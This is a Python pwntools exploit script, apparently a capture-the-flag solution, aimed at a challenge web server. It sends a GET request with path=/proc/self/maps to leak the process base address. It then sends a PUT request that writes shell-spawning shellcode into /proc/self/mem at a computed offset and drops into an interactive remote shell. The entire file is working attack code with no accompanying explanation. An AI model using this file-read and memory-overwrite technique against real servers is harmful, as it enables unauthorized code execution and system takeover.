#!/home/forke/Desktop/CTF/C2C/pwn/ns3/myenv/bin/python
from pwn import *
import re
import sys
import time
import os

exe = './src/server'
elf = ELF(exe)
context.binary = exe
context.log_level = 'info'

host = 'challenges.1pc.tf'
port = 31933

IS_REMOTE = True 
if args.LOCAL:
    IS_REMOTE = False

print(f"[*] Running in {'REMOTE' if IS_REMOTE else 'LOCAL'} mode")

if IS_REMOTE:
    io = remote(host, port)
else:
    os.system("killall server 2>/dev/null")
    server_proc = process([exe])
    server_proc.recvuntil(b"Server listening on port 8080")
    io = remote('localhost', 8080)

print("[*] Sending GET request for /proc/self/maps...")
get_request = b"GET /?path=/proc/self/maps HTTP/1.1\r\nHost: localhost\r\nConnection: close\r\n\r\n"
io.send(get_request)

try:
    response = io.recvall()
except:
    pass

base_addr = None
try:
    maps_data = response.decode(errors='ignore')
    matches = list(re.finditer(r'^([0-9a-f]+)-([0-9a-f]+) ([-rwxp]+) ([0-9a-f]+) [0-9a-f]+:[0-9a-f]+ [0-9]+ +(.+)$', maps_data, re.MULTILINE))
    
    candidates = []
    for m in matches:
        path = m.group(5)
        offset = int(m.group(4), 16)
        if path.startswith('[') and path.endswith(']'):
            continue
        if offset == 0:
            candidates.append(int(m.group(1), 16))
            
    if candidates:
        base_addr = candidates[0]
        print(f"[+] Found Base Address: {hex(base_addr)}")
    else:
        m = re.search(r'^([0-9a-f]+)-[0-9a-f]+ r-xp 00000000', maps_data, re.MULTILINE)
        if not m:
             m = re.search(r'^([0-9a-f]+)-[0-9a-f]+ r--p 00000000', maps_data, re.MULTILINE)
        
        if m:
             base_addr = int(m.group(1), 16)
             print(f"[+] Fallback Base Address: {hex(base_addr)}")
        else:
             print("[-] Failed to find base address.")
             sys.exit(1)
        
except Exception as e:
    print(f"[-] Error parsing maps: {e}")
    sys.exit(1)

target_offset = 0x23f7f
target_addr = base_addr + target_offset
print(f"[*] Target Address: {hex(target_addr)}")

shellcode = asm(shellcraft.amd64.linux.findpeersh())

if IS_REMOTE:
    io = remote(host, port)
else:
    io = remote('localhost', 8080)

print("[*] Sending PUT request to overwrite memory...")
put_path = f"/proc/self/mem"
put_offset = target_addr
payload = shellcode

request_line = f"PUT /?path={put_path}&offset={put_offset} HTTP/1.1\r\n"
headers = f"Host: localhost\r\nContent-Length: {len(payload)}\r\nConnection: keep-alive\r\n\r\n"
put_request = request_line.encode() + headers.encode() + payload

io.send(put_request)

print("[+] Enjoy your shell!")
io.sendline(b"id")
io.interactive()
